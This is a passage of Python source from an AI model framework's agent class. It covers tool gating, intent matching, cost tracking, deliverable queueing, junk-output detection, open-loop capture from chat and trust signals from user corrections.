        )

    # ── Artifact context (feedback loop) ──

    # Tools whose output creates a mutable artifact the user can refine.
    _ARTIFACT_TOOLS: frozenset[str] = frozenset({  # arch:deterministic — tool classification for artifact tracking
        "create_presentation", "generate_kb_presentation", "research_and_present",
        "update_presentation",
        "create_infographic",
        "scrape_url", "research_scrape",
    })

    # How to extract artifact info from each tool's result dict.
    @staticmethod
    def _extract_artifact(tool_name: str, result: dict) -> dict | None:
        """Extract artifact metadata from a tool result, if it produced one."""
        if not isinstance(result, dict) or result.get("error"):
            return None

        path = result.get("path") or result.get("saved_to") or result.get("companion") or ""
        if not path:
            return None
        # Normalize path separators — Windows backslashes break path resolution
        path = path.replace("\\", "/")

        # Infer type from tool name or file extension
        if "presentation" in tool_name or path.endswith(".pptx"):
            atype = "presentation"
        elif tool_name == "create_infographic" or path.endswith(".svg"):
            atype = "infographic"
        elif "scrape" in tool_name or "research" in tool_name:
            atype = "source"
        else:
            atype = "document"

        meta = {}
        for key in ("slides", "scraped", "kb", "project", "topic", "message", "layout", "theme"):
            if key in result:
                meta[key] = result[key]

        return {"type": atype, "path": path, "metadata": meta}

    async def _capture_artifact(
        self, conversation_id: str, tool_name: str, result: dict,
    ) -> None:
        """If a tool produced an artifact, set it as the in-focus artifact."""
        if tool_name not in self._ARTIFACT_TOOLS:
            return
        artifact = self._extract_artifact(tool_name, result)
        if artifact and self._memory:
            await self._memory.set_artifact(
                conversation_id,
                artifact["type"],
                artifact["path"],
                artifact.get("metadata"),
            )

    async def _apply_reply_hook(self, text: str, conversation_id: str) -> str:
        """Run the before_agent_reply plugin hook chain on `text`.

        Returns the (possibly mutated) reply text. fail_closed: a handler
        exception or explicit veto replaces the reply with a stub message
        rather than letting tampered/incomplete content through.
        """
        if self._hooks is None or not text:
            return text
        try:
            from agntspace.plugins.hooks import HookContext, HookName
            ctx = HookContext(
                hook=HookName.BEFORE_AGENT_REPLY,
                reply_text=text,
                conversation_id=conversation_id,
            )
            await self._hooks.fire(HookName.BEFORE_AGENT_REPLY, ctx)
            if ctx.veto:
                log.info("reply vetoed by plugin %s: %s", ctx.plugin_name, ctx.veto_reason)
                return "⚠ Reply withheld by plugin policy."
            return ctx.reply_text or text
        except Exception:
            log.exception("hook bus error in before_agent_reply")
            return text

    def _extract_memory_refs(self, result: dict) -> list[str]:
        """Pull entity/triple/memory IDs from a memory-recall tool result.

        Heuristic: looks for common keys across our memory tools — `entities`,
        `triples`, `results`, `hits`, `articles`, `memories` — and extracts
        a best-guess identifier from each item (slug, id, path, or name).
        Returns a deduped list, capped at 20 refs.
        """
        refs: list[str] = []
        if not isinstance(result, dict):
            return refs

        def _take(item: object) -> str | None:
            if isinstance(item, str):
                return item
            if isinstance(item, dict):
                for key in ("slug", "id", "path", "entity", "subject", "name", "title"):
                    val = item.get(key)
                    if isinstance(val, str) and val:
                        return val
            return None

        for key in ("entities", "triples", "results", "hits", "articles", "memories"):
            items = result.get(key)
            if isinstance(items, list):
                for item in items[:20]:
                    ref = _take(item)
                    if ref and ref not in refs:
                        refs.append(ref)
                        if len(refs) >= 20:
                            return refs
        return refs

    def _active_skills(self) -> list[str]:
        """Return the names of skills currently loaded into the system prompt.

        Used by the decision logger to capture which skills were in force when
        an action was taken. Returns empty list if no loader is available.
        """
        if not self._skill_loader:
            return []
        try:
            return [s.name for s in self._skill_loader.get_active_skills()]  # type: ignore[attr-defined]
        except Exception:
            try:
                return sorted(self._skill_loader._skills.keys())  # type: ignore[attr-defined]
            except Exception:
                return []

    async def _execute_local_tool(self, tool_name: str, tool_input: dict) -> dict:
        """Execute a tool in local mode. Tries registry first, then tool executor.

        Uses async_handler when available (we're already in an event loop,
        so sync wrappers that call run_until_complete would deadlock).
        """
        from agntspace.llm.base import arguments_error_result  # noqa: PLC0415
        _cut = arguments_error_result(tool_name, tool_input)
        if _cut is not None:  # cut-off arguments: refuse with the true reason
            return _cut
        await self._enrich_for_gate(tool_name, tool_input)  # B3: see _execute_tool
        if tool_name == "send_email":
            tool_input = dict(tool_input)
        # The same gates as the cloud path, from the same method: contract
        # (block / confirm tier, 2026-08-04), untrusted-content escalation and
        # trust. Local mode used to run its own copy, which checked only
        # registered tools — an MCP tool, which the registry's tool table does
        # not hold, ran ungated (SEC-01) — and had no trust check at all.
        _refusal, _gate_action, _trust = await self._run_tool_gates(tool_name, tool_input)
        if _refusal is not None:
            return _refusal
        # The same resolution as the cloud path: an async handler is awaited,
        # a sync handler or the executor runs in a worker thread. Calling them
        # here directly blocked the loop for the length of the call, and a
        # handler bridging to async through ``_run_async`` hung for 30 s.
        return await self._dispatch_tool(tool_name, tool_input)

    def _load_local_intents(self) -> list[dict]:
        """Load intent patterns from the local-intents skill config.

        Mtime-gated cache: re-reads the YAML whenever the file on disk has
        changed since the last load. Tuning intents (user edits or shipped
        upgrades via SkillSync) takes effect on the next match attempt
        without a server restart. Mirrors the hot-reload policy of the
        local prompt config to keep skills-driven tuning consistent.
        """
        import yaml

        if not self._skill_loader:
            return getattr(self, "_local_intents_cache", [])
        skills_dir = self._skill_loader._skills_dir
        config_path = skills_dir / "_meta" / "local-intents" / "config" / "intents.yaml"
        if not config_path.is_file():
            self._local_intents_cache = []
            self._local_intents_mtime = 0.0
            return []
        try:
            mtime = config_path.stat().st_mtime
        except OSError:
            return getattr(self, "_local_intents_cache", [])

        cached_mtime = getattr(self, "_local_intents_mtime", None)
        cached = getattr(self, "_local_intents_cache", None)
        if cached is not None and cached_mtime == mtime:
            return cached
        intents: list[dict] = []
        try:
            with open(config_path, encoding="utf-8") as f:
                intents = yaml.safe_load(f) or []
            log.info("Loaded %d local intents from %s", len(intents), config_path)
        except Exception:
            log.warning("Failed to load local intents config", exc_info=True)

        self._local_intents_cache = intents
        self._local_intents_mtime = mtime
        return intents

    _AFFIRMATIVE_RE = re.compile(
        r"^(yes|yeah|yep|yup|sure|ok|okay|go ahead|do it|please|please do|"
        r"absolutely|definitely|of course|go for it|let'?s do it|affirmative)\.?!?$",
        re.IGNORECASE,
    )

    def _match_local_intent(
        self, message: str, last_assistant: str | None = None,
    ) -> tuple[str, dict] | None:
        """Match user message to a tool call using skill-defined intent patterns.

        Returns (tool_name, tool_input) or None if no match.
        Patterns are loaded from skills/_meta/local-intents/config/intents.yaml.

        When the user sends an affirmative follow-up ("yes", "do it", etc.)
        AND the last assistant message offered to do something, we match
        the *assistant's* text against intents. This handles the common
        pattern: agent asks "would you like me to check email?" → user "yes".
        """
        import re as _re

        msg = message.lower().strip()
        intents = self._load_local_intents()

        for intent in intents:
            patterns = intent.get("patterns", [])
            for pattern in patterns:
                if _re.search(pattern, msg, _re.IGNORECASE):
                    tool = intent["tool"]
                    params = dict(intent.get("params", {}))

                    # Extract dynamic parameter if configured
                    extract = intent.get("param_extract")
                    param_key = intent.get("param_key")
                    if extract and param_key:
                        m = _re.search(extract, msg, _re.IGNORECASE)
                        if m:
                            params[param_key] = m.group(1).strip() if m.lastindex else msg

                    # Support multiple extracts (param_extracts: [{pattern, key}])
                    for extra in intent.get("param_extracts", []):
                        ep = extra.get("pattern")
                        ek = extra.get("key")
                        if ep and ek:
                            em = _re.search(ep, msg, _re.IGNORECASE)
                            if em:
                                params[ek] = em.group(1).strip() if em.lastindex else ""

                    return (tool, params)

        # Affirmative follow-up: match the assistant's offer against intents
        if last_assistant and self._AFFIRMATIVE_RE.match(msg):
            for intent in intents:
                for pattern in intent.get("patterns", []):
                    if _re.search(pattern, last_assistant.lower(), _re.IGNORECASE):
                        log.info("Affirmative follow-up matched intent %s from assistant context",
                                 intent["name"])
                        return (intent["tool"], dict(intent.get("params", {})))

        return None

    def _load_knowledge_fallback_config(self) -> dict:
        """Load the local-mode knowledge-fallback knobs (Rule 12 strategy).

        Falls back to ``_KNOWLEDGE_FALLBACK_DEFAULTS`` on every failure
        mode (no loader, missing file, malformed YAML) so the fallback
        path never crashes. Mirrors ``preflight._resolve_config``.
        """
        cfg = dict(_KNOWLEDGE_FALLBACK_DEFAULTS)
        loader = self._skill_loader
        if loader is None or not hasattr(loader, "load_skill_config_file"):
            return cfg
        try:
            block = loader.load_skill_config_file(
                "local-intents", "knowledge_fallback.yaml",
            )
        except Exception:
            return cfg
        if isinstance(block, dict):
            for k, v in block.items():
                if k in cfg and v is not None:
                    cfg[k] = v
        return cfg

    def _maybe_knowledge_fallback_tools(
        self, user_message: str, tool_defs: list[dict] | None,
    ) -> tuple[list[dict], str] | None:
        """Local no-command-match path: if the message is a question about
        the user's OWN vault content, return a NARROWED search-tool set +
        a focused system instruction so the model can search instead of
        refusing blind (2026-06-17 architectural fix).

        Returns ``None`` — caller proceeds to the legacy plain-streaming
        dead-end — when:
        * the fallback is disabled in YAML
        * the message carries no personal-content signal
        * no search tool survives the contract-filter intersection

        Pure-ish: reads config + runs a regex check; no side effects.
        """
        if not tool_defs:
            return None
        cfg = self._load_knowledge_fallback_config()
        if not cfg.get("enabled", True):
            return None
        signals = cfg.get("signal_patterns") or []
        if not _is_personal_content_question(user_message, signals):
            return None
        wanted = [t for t in (cfg.get("search_tools") or []) if isinstance(t, str)]
        wanted_set = set(wanted)
        narrowed = [
            d for d in tool_defs
            if isinstance(d, dict) and d.get("name") in wanted_set
        ]
        if not narrowed:
            return None
        # Preserve the YAML priority order (query_knowledge first).
        order = {name: i for i, name in enumerate(wanted)}
        narrowed.sort(key=lambda d: order.get(d.get("name"), 999))
        system = str(
            cfg.get("search_system")
            or _KNOWLEDGE_FALLBACK_DEFAULTS["search_system"]
        )
        return narrowed, system

    def _resolved_model_form(self, observed: str) -> str:
        """Return the routing-resolved form of an observed model name.

        cost_log stamps the facade's ``model_name`` ("openai/gpt-5.6-terra");
        a provider RESPONSE echoes the bare id ("gpt-5.6-terra"). Health
        aggregation buckets by exact string, so an event stamped with the
        echo splits one model's evidence across two buckets — junk_rate =
        junk/calls can never fire from a bucket with 0 calls. When the
        active model IS the observed one (exact, or its id part after the
        provider prefix), stamp the resolved form. A non-matching observed
        name (e.g. a fallback model's echo) is returned as-is — a split
        bucket is honest; junk blamed on the primary the fallback answered
        for is not.
        """
        active = (
            getattr(self._llm, "model_name", None)
            or getattr(self._llm, "_model", None)
            or ""
        )
        if observed and active and (
            active == observed or active.split("/", 1)[-1] == observed
        ):
            return active
        return observed

    async def _record_cost(
        self, input_tokens: int, output_tokens: int,
        conversation_id: str | None = None, action: str = "chat",
        model: str | None = None,
        cache_read_tokens: int = 0, cache_write_tokens: int = 0,
        provider_cost: float | None = None,
        goal_id: str | None = None,
        attribution: object | None = None,
    ) -> None:
        """Record token cost if cost tracker is available."""
        if not self._cost_tracker:
            return
        try:
            # Auto-inherit goal_id from contextvar when not explicitly passed
            if not goal_id:
                from agntspace.activity.decisions import current_goal_id
                goal_id = current_goal_id() or None
            # B3: self._llm is the RoutingProvider facade, which exposes the
            # active model via `model_name` (delegating to _active), NOT
            # `_model`. Reading `_model` off the facade always returned
            # "unknown", so every cost row was mis-attributed and the YAML
            # `_default` pricing (an over-estimate) drove budget enforcement.
            actual_model = (
                model
                or getattr(self._llm, "model_name", None)
                or getattr(self._llm, "_model", None)
                or "unknown"
            )
            await self._cost_tracker.record(
                model=actual_model,
                input_tokens=input_tokens,
                output_tokens=output_tokens,
                conversation_id=conversation_id,
                action=action,
                cache_read_tokens=cache_read_tokens,
                cache_write_tokens=cache_write_tokens,
                provider_cost=provider_cost,
                goal_id=goal_id,
                attribution=attribution,
            )
        except Exception:
            pass

    async def _check_budget(self) -> None:
        """Pre-flight budget gate.  Raises BudgetExceededError when over budget.

        P4.4 — consults the prefetch cache first. Cache miss falls through
        to live ``check_budget_or_raise``. Cache hit short-circuits the
        SQLite read; staleness window is bounded by the prefetch TTL
        (5s default).
        """
        if not self._cost_tracker:
            return
        cache = self._prefetch_cache
        if cache is not None:
            try:
                cached = cache.get_budget()
                if cached is not PREFETCH_MISS:
                    # Cached snapshot already passed budget-check; nothing to raise.
                    return
            except Exception:
                log.debug("prefetch cache get_budget failed", exc_info=True)
        await self._cost_tracker.check_budget_or_raise()

    async def _gate_deliverable(
        self, conversation_id: str, user_message: str, *, agent_key: str | None = None,
    ) -> str:
        """Hand a multi-step deliverable request to a work-queue job.

        Returns the acknowledgement to reply with, or ``""`` to let the
        ordinary chat turn run. **Every uncertainty returns ""** — no work
        queue, cues that do not match, a confirm call that errors or times
        out, an unroutable kind, a failed enqueue, an empty acknowledgement.
        A gate that can swallow a message is worse than no gate, so the only
        thing it is allowed to do is add a fast path.

        Not gated: a bot thread (the user addressed that persona, and it has
        its own tools), and any turn with no work queue wired.
        """
        from agntspace.agent import deliverable_gate as gate

        if self._work_queue is None:
            return ""
        if agent_key and agent_key not in ("", "main"):
            return ""
        try:
            config = self._deliverable_gate_config
            if config is None:
                config = gate.load_config(getattr(self, "_skill_loader", None))
                self._deliverable_gate_config = config

            intent = gate.match_cues(user_message, config)
            if intent is None:
                return ""

            # The fast-tier confirm has the final say and extracts the topic.
            # It is hard-bounded: this gate exists to answer FAST, so a slow
            # provider must never make it slower than the path it replaced.
            confirm = config.confirm if isinstance(config.confirm, dict) else {}
            if confirm.get("enabled", True):
                intent = await self._confirm_deliverable(intent, user_message, config)
                if intent is None:
                    return ""

            payload = {
                "conversation_id": conversation_id,
                "request": user_message,
                "kind": intent.kind,
                "workflow_id": intent.workflow_id,
                "topic": intent.topic or user_message,
                "language": intent.language,
                "budget": dict(config.budget or {}),
            }
            # deduplicate=False: two decks about the same topic are two decks.
            # The user asking twice means they want it twice, and silently
            # returning the first job's id would look like nothing happened.
            job_id = await self._work_queue.enqueue(
                gate.JOB_TYPE, payload, deduplicate=False,
            )
            if not job_id:
                return ""

            ack = gate.acknowledgement(intent, int(job_id), config)
            if not ack:
                # A job nobody was told about is a job that does not exist as
                # far as the user is concerned. Rather than reply with nothing,
                # fall through to the ordinary turn.
                log.warning("deliverable gate: no acknowledgement text for %r; not gating", intent.language)
                return ""

            self._log_activity(
                "agent", "deliverable_queued",
                f"Queued a {intent.kind} as job #{job_id}",
                {"job_id": job_id, "kind": intent.kind, "workflow": intent.workflow_id,
                 "topic": intent.topic, "matched": f"{intent.matched_verb}+{intent.matched_noun}",
                 "confirmed_by_model": intent.confirmed_by_model},
                importance="medium",
            )
            return ack
        except Exception:
            log.debug("deliverable gate failed; running the ordinary turn", exc_info=True)
            return ""

    async def _confirm_deliverable(self, intent, user_message: str, config):
        """One fast-tier call: is this really a commission, and about what?

        Returns the intent with its topic filled in, or ``None`` for "not a
        deliverable" — which is also what a timeout, an error, or an
        unparseable answer returns. The bound is the point: the gate promises
        a reply in seconds.
        """
        from agntspace.agent import deliverable_gate as gate

        confirm = config.confirm if isinstance(config.confirm, dict) else {}
        prompt = str(confirm.get("prompt") or "").strip()
        if not prompt or self._llm is None:
            return None
        try:
            timeout = float(confirm.get("timeout_seconds", 20) or 20)
        except (TypeError, ValueError):
            timeout = 20.0
        try:
            from agntspace.llm.base import Message as LLMMessage

            kwargs: dict = {}
            tier = str(confirm.get("tier") or "").strip()
            if tier and self._model_router is not None:
                try:
                    resolved = self._model_router.resolve(tier)
                    if resolved:
                        kwargs["model"] = resolved
                except Exception:
                    log.debug("deliverable gate: tier %r unresolved; provider default", tier)
            try:
                kwargs["max_tokens"] = int(confirm.get("max_tokens", 16000) or 16000)
            except (TypeError, ValueError):
                pass
            response = await asyncio.wait_for(
                self._llm.complete(
                    messages=[LLMMessage(role="user", content=prompt.replace("{message}", user_message))],
                    **kwargs,
                ),
                timeout=timeout,
            )
            ok, kind, topic = gate.parse_confirmation(getattr(response, "content", "") or "")
        except TimeoutError:
            log.info("deliverable gate: confirm timed out after %.0fs — ordinary turn", timeout)
            return None
        except Exception:
            log.debug("deliverable gate: confirm call failed — ordinary turn", exc_info=True)
            return None
        if not ok:
            return None

        from dataclasses import replace as _replace

        workflow_id = config.kinds.get(kind or intent.kind) or intent.workflow_id
        return _replace(
            intent,
            kind=(kind or intent.kind),
            workflow_id=workflow_id,
            topic=topic or intent.topic,
            confirmed_by_model=True,
        )

    def _llm_progress_to_turn_note(self, conversation_id: str):
        """The sink ``chat_stream`` installs for its turn (see llm/progress.py):
        a provider retry or fallback becomes the turn's ``note`` on the
        TurnRegistry row the status endpoint serves. Bound to ONE
        conversation id at install time, so the event can never land on
        another turn's row. Never raises — progress must not break the call.
        """
        registry = self._turn_registry

        def _sink(event: dict) -> None:
            if registry is None:
                return
            try:
                registry.set_note(conversation_id, event)
            except Exception:
                log.debug("TurnRegistry.set_note failed", exc_info=True)

        return _sink

    @staticmethod
    def _is_junk_response(text: str) -> bool:
        """Detect junk JSON that small models output instead of real content.

        Local models (especially small ones) sometimes emit raw tool call JSON,
        schema definitions, or empty objects instead of following instructions.
        """
        if not text or not text.strip():
            return True
        stripped = text.strip()
        # Raw JSON object (tool call, schema, empty)
        if stripped.startswith("{") and stripped.endswith("}"):
            if any(k in stripped for k in ('"function"', '"type":', '"$schema"', '"name":', '"parameters"', '"tool_code"', '"tool_name"')):
                return True
            if len(stripped) < 20:  # e.g. {} or {"type": "text"}
                return True
        # JSON array of tool calls
        if stripped.startswith("[") and '"function"' in stripped:
            return True
        return False

    async def _record_pulse(self, pulse_type: str, details: str | None = None) -> None:
        """Record agent activity as a pulse on the cardiogram."""
        if self._heartbeat:
            try:
                await self._heartbeat.record_pulse(pulse_type, details)
            except Exception:
                pass

    async def _extract_entities(self, message: str, is_user: bool = True) -> None:
        """Extract entities and triples from messages in real-time.

        User messages: authority=explicit (user stated it)
        Assistant messages: authority=system (agent synthesized it)
        Fast regex runs always. LLM triple extraction for 50+ word messages.
        """
        if not self._memory_engine:
            return
        try:
            links = await self._memory_engine.extract_from_conversation(message, is_user=is_user)
            if links:
                log.debug("Entities extracted (%s): %s",
                          "user" if is_user else "assistant", ", ".join(links))
        except Exception:
            log.debug("Entity extraction failed", exc_info=True)

    def _index_chat_mention(self, text: str, conversation_id: str) -> None:
        """Phase 2 second-brain — scan a chat message for entity references
        and emit ``(chat:<conv_id>, references, entity)`` triples.

        Channel-agnostic: the conversation_id encodes the channel
        (``channel-telegram-12345``, ``channel-whatsapp-67890``, plain
        UUIDs for web chat). The MentionsPanel resolves the prefix and
        deep-links to ``/chat?conversation_id=...``. Adding a new channel
        adds zero code here — the channel adapter routes through
        ``agent.chat_stream`` like every other surface.

        Same-conversation messages share dedup (one triple per
        (entity, conversation)) so an entity referenced 50 times in one
        thread surfaces as one entry, not 50. The graph's existing
        ``add_triple`` dedup mechanism handles this naturally.

        Sync inline call — the scanner is sub-millisecond on short text
        and the graph add is just a dict insert. Failures are swallowed
        by ``MentionIndexer.index()`` itself; this wrapper exists only
        so the four chat hook sites have one place to call.
        """
        if self._mention_indexer is None:
            return
        if not text or not conversation_id:
            return
        try:
            self._mention_indexer.index(  # type: ignore[attr-defined]
                text,
                source_path=f"chat:{conversation_id}",
                context_type="chat",
            )
        except Exception:
            log.debug("MentionIndexer failed for chat", exc_info=True)

    def _check_journal_candidate(self, message: str) -> None:
        """Check if a message is thinking-out-loud and flag it for journaling."""
        if not self._journal:
            return
        from agntspace.journal.service import JournalService

        if JournalService.is_thinking_out_loud(message):
            log.info("Thinking-out-loud detected: %s...", message[:60])
            # The agent's system prompt tells it to ask "Save to journal?"
            # Actual saving happens when user confirms via the journal API

    def _tool_round_kwargs(self, mkw: dict) -> dict:
        """``mkw`` plus the tool-round output ceiling (models.yaml
        ``tool_round_output``). Never overrides a ``max_tokens`` the caller
        already chose; fail-soft to ``mkw`` unchanged."""
        if "max_tokens" in mkw:
            return mkw
        try:
            router = self._model_router
            model = mkw.get("model") or getattr(self._llm, "_model", "") or ""
            ceiling = router.tool_round_max_tokens(model) if router is not None else None
        except Exception:
            log.debug("tool-round ceiling lookup failed (non-fatal)", exc_info=True)
            ceiling = None
        return {**mkw, "max_tokens": ceiling} if ceiling else mkw

    def _known_tool_names(self) -> frozenset[str]:
        """Every tool name the agent can be asked to call — the static
        definitions plus whatever integrations registered at boot. Fail-soft
        to the static set; never raises into a chat turn."""
        try:
            from agntspace.agent.tools import TOOL_DEFINITIONS  # noqa: PLC0415
            names = {str(t.get("name", "")).lower() for t in TOOL_DEFINITIONS}
        except Exception:
            names = set()
        try:
            if self._registry:
                names |= {str(t.get("name", "")).lower() for t in self._registry.list_tools()}
        except Exception:
            log.debug("registry tool names unavailable (non-fatal)", exc_info=True)
        return frozenset(n for n in names if n)

    async def _capture_open_loops_from_chat(self, message: str) -> None:
        """E — cue-capture actionable intents stated in CHAT (2026-07-15).

        The open-loops store was materialized from ``journal/user/*.md`` ALONE,
        so "need to buy a Polyform air nozzle" said in chat — the channel where
        users most naturally state intents — was silently dropped. It never
        reached the ambient block, so a later "what do I need to buy?" answered
        from an incomplete list without knowing it was incomplete.

        Same engine + same ``cues.yaml`` as the journal path (Rule 12 — no LLM,
        no strategy here): a line means the same thing wherever it's said. The
        capture lands in the durable ledger, then the store is re-materialized
        WITHOUT the LLM curator so the item is in the ambient block on the very
        next turn — curation catches up on the next journal/cron materialize.

        Fire-and-forget + fail-soft: NEVER raises into a chat turn.
        """
        try:
            # The vault writer lives on app.state (injected post-hoc), NOT on
            # the Agent — there is no `self._writer`. Referencing it raised
            # AttributeError on EVERY chat turn (caught by the outer except, so
            # non-fatal, but chat open-loop capture never actually ran since it
            # shipped 2026-07-15). Resolve it the same way `settings` is below.
            writer = getattr(getattr(self, "_app_state", None), "vault_writer", None)
            if not message or not self._vault or writer is None:
                return
            from agntspace.infra.timezone import local_today  # noqa: PLC0415
            from agntspace.memory.open_loops import (  # noqa: PLC0415
                add_captured_loops,
                capture_from_text,
                load_chat_filter_config,
                load_curation_config,
                load_identity_config,
                load_intent_cues,
                load_question_prefixes,
                materialize_curated,
            )
            settings = getattr(getattr(self, "_app_state", None), "settings", None)
            root = str(getattr(settings, "root_dir", "") or "")
            # The user's calendar day, not the OS's: `source_date` here is the
            # same field the tool path stamps via local_today(), and open loops
            # are read back against journal/memory files named on the local
            # calendar. Left on date.today() this one feature bucketed on two
            # different clocks depending on whether it was reached from chat or
            # from the tool.
            today = local_today()
            # Tag the turn + the writer. This scanner is the SAFETY NET (it fires
            # on every message in case the model never calls the tool); the tool
            # is the deliberate record. Marking who captured what, on which turn,
            # is what lets the tool supersede this row instead of the user
            # getting the same item twice (2026-08-06).
            from agntspace.activity.decisions import current_correlation_id  # noqa: PLC0415
            # A line that names one of the agent's own tools is an instruction
            # to the agent, not an intent to keep (2026-09-14: "call
            # browser_submit on ref_13" sat on the user's to-do list). The
            # registry is the source — never a hand-kept list of tool names.
            loops = capture_from_text(
                message, load_intent_cues(root), source_date=today,
                question_prefixes=load_question_prefixes(root),
                capture_turn=current_correlation_id(), capture_source="chat_cue",
                chat_cfg=load_chat_filter_config(root),
                known_tool_names=self._known_tool_names(),
            )
            if not loops:
                return
            icfg = load_identity_config(root)
            _all, added = add_captured_loops(
                writer, loops, vault_reader=self._vault, identity_cfg=icfg,
            )
            if not added:
                return  # already known — nothing captured, nothing to announce
            # Re-materialize so the ambient block reflects the capture NEXT turn.
            # llm=None skips the A+B curator: this runs on a chat turn and must
            # stay cheap + deterministic; the next full materialize curates.
            await materialize_curated(
                self._vault, writer, load_intent_cues(root),
                curation_cfg=load_curation_config(root), identity_cfg=icfg, llm=None,
                today=today, today_date=today,
            )
            self._log_activity(
                "memory", "open_loop_captured",
                f"Captured {len(added)} open loop(s) from chat",
                {"items": [lp.text for lp in added],
                 "categories": sorted({lp.category for lp in added}),
                 "source": "chat_cue"},
                importance="low",
            )
        except Exception:
            log.debug("chat open-loop capture failed (non-fatal)", exc_info=True)

    async def _check_correction_signal(self, user_text: str, conversation_id: str | None = None) -> None:
        """Is this user message a correction? Feed the answer to trust.

        When the user says "no", "wrong", "fix this", etc., this is an
        implicit negative trust signal for the domain of the last tool call.

        Typed decisions (2026-09-22): the router is asked first (site
        ``chat_correction``, PRIVATE data class — the message and the reply it
        answers — so it is refused until the owner opts that tier in). Its
        answer is a language-agnostic judgement; the regex patterns from
        signals.yaml (Rule #12; English-only by nature) decide when the router
        answers nothing.
        """
        if not self._trust_service:
            return
        try:
            from agntspace.trust.service import detect_correction, domain_for_action
            result = await self._typed_correction_signal(user_text, conversation_id)
            if result is _UNDECIDED:
                result = detect_correction(user_text)
            if not result:
                return
            rating, weight = result
            # Find the domain of the last tool call in this conversation
            domain = "general"
            if hasattr(self, "_last_tool_contract_action") and self._last_tool_contract_action:
                domain = domain_for_action(self._last_tool_contract_action)
            self._trust_service.record_feedback(domain, rating, weight=weight)
            log.debug("Trust correction signal: %s (%.1f) for domain '%s'", rating, weight, domain)
        except Exception:
            log.debug("Correction signal check failed", exc_info=True)

    async def _typed_correction_signal(
        self, user_text: str, conversation_id: str | None,
    ) -> tuple[str, float] | None | object:
        """The router's answer to "is this a correction?" as a trust signal.

        Returns ``(rating, weight)`` for a correction, ``None`` for a message
        the router judged NOT a correction (authoritative in primary mode —
        the regexes do not get a second opinion), or ``_UNDECIDED`` when the
        router did not answer (no key, tier refused, provider failure, shadow
        mode — every case recorded by the router) so the caller falls back to
        the regex patterns. Thresholds + weights are the site's policy.
        """
        router = getattr(self, "_decision_router", None)
        if router is None:
            return _UNDECIDED
        try:
            site = router.site(_TYPED_CORRECTION_SITE)
        except Exception:
            return _UNDECIDED
        reply = ""
        if conversation_id and self._memory is not None:
            try:
                recent = await self._memory.get_messages(conversation_id, limit=6)
                for m in reversed(list(recent or [])):
                    if getattr(m, "role", "") == "assistant" and str(getattr(m, "content", "") or "").strip():
                        reply = str(m.content)
                        break
            except Exception:
                log.debug("typed correction: previous reply unavailable", exc_info=True)
        state = {"assistant_reply": site.excerpt(reply), "user_message": site.excerpt(user_text)}
        try:
            outcome = await router.decide(
                _TYPED_CORRECTION_SITE, state, context={"conversation_id": conversation_id or ""},
            )
        except Exception:
            log.error("typed correction signal raised; using the regex patterns", exc_info=True)
            return _UNDECIDED
        if outcome is None:
            return _UNDECIDED
        p = outcome.probability("correction")
        if p is None:
            return _UNDECIDED
        rules = site.thresholds if isinstance(site.thresholds, dict) else {}
        signal: tuple[str, float] | None = None
        for rating in ("redo", "needs_improvement"):
            rule = rules.get(rating) if isinstance(rules.get(rating), dict) else {}
            try:
                min_p = float(rule.get("min_probability", 0.85 if rating == "redo" else 0.6))
                weight = float(rule.get("weight", 1.0 if rating == "redo" else 0.6))
            except (TypeError, ValueError):
                continue
            if p >= min_p:
                signal = (rating, weight)
                break
        if not outcome.applies:
            # shadow: record beside what the regexes would have said
            from agntspace.trust.service import detect_correction

            regex = detect_correction(user_text)
            with contextlib.suppress(Exception):
                await router.record_shadow_comparison(
                    outcome,
                    {"regex": regex[0] if regex else None, "typed": signal[0] if signal else None, "probability": round(p, 3)},
                    agreed=(bool(regex) == bool(signal)),
                )
            return _UNDECIDED
        return signal

    # ─────────────────────────────────────────────────────────────────
    # Agent-mediated work primitive (Rule #9 / #17)
    # ─────────────────────────────────────────────────────────────────
    #
    # Every non-chat mutating flow (watcher, heartbeat, daily cycle, cron,
    # webhook, work queue handler, etc.) routes through ``invoke_skill``
    # instead of calling a service method directly. This gives each flow:
    #
    #   1. A correlation scope prefixed with the skill name → visible in
    #      /decisions as its own causal chain.
    #   2. Contract gating via the dispatched subagent's tool grants and
    #      the global ContractEnforcer.
    #   3. A mutation counter that verifies real work actually happened —
    #      a hallucinated "I ingested the files!" with no tool calls or
    #      vault writes gets flagged as SkillZeroEffect.
    #   4. A structured outcome the caller can log, re-queue, or surface
    #      in an action plan item for SkillSchool / the tuner.
    #
    # Callers who hit ``SkillZeroEffect`` should enqueue retry through
    # the persistent work queue — never silently fall back. The whole
    # point of this primitive is that silent fallbacks obscure real
    # failure modes of the current LLM and block the learning loop.

    @record_skill_run
    async def invoke_skill(
        self,
        skill_name: str,
        args: dict | None = None,
        *,
        agent_name: str = "librarian",
        caller: str = "system",
        task_override: str | None = None,
        prefer_local: bool = False,
        model: str | None = None,
        effort: str | None = None,
    ) -> SkillOutcome:
        """Run a skill through the full agent pipeline and verify effect.

        Args:
            skill_name: The skill SKILL.md name (e.g. ``kb-ingest``). Used
                only for correlation scope + decision logging metadata —
                the actual tools the subagent may call come from the
                subagent's own skill/tier grants.
            args: Arguments describing the work unit, e.g. ``{"slug": "general"}``.
                Serialized into the dispatched task text.
            agent_name: Which specialist subagent runs the skill. Defaults
                to ``librarian`` because Stage 1 migrates the KB ingest
                watcher path. Callers for other skills (memory, reflection,
                research) pass the matching specialist explicitly.
            caller: Short identifier for the upstream caller (``watcher``,
                ``heartbeat``, ``cron``, ``webhook``). Surfaced in the
                decision record's ``triggered_by`` field so the /decisions
                page shows origin.
            task_override: Full task string, used when callers want to
                pass a pre-built prompt. When None, ``args`` is rendered
                into a minimal JSON-ish task body.
            model: An explicit model for this run — a tier name or an exact
                ``provider/model`` (the person who pressed Run chose it).
                Outranks every assignment and the skill's own tier.
            effort: Optional reasoning effort for this run's resolved model.
                Unsupported choices fail before dispatch; defaults remain unchanged.

        Returns:
            SkillOutcome with the verdict + counter snapshot + the
            subagent's narrative reply. Never returns a silent failure.

        Raises:
            SkillZeroEffect: When the dispatch completed but nothing the
                skill claimed to do actually happened — zero tool calls,
                zero vault writes, zero triples added. The caller MUST
                re-queue (work queue + action plan item) instead of
                trusting the narrative.
            ValueError: When the target agent or skill is unknown.
        """
        from agntspace.activity.decisions import (
            correlation_scope,
            current_correlation_id,
            current_run_id,
            mutation_scope,
            new_correlation_id,
            reset_policy_id,
            reset_prefer_local,
            reset_run_id,
            set_policy_id,
            set_prefer_local,
            set_run_id,
        )
        from agntspace.llm.provider import skill_effort_scope

        effort_model = ""
        if effort:
            if self._orchestrator is None:
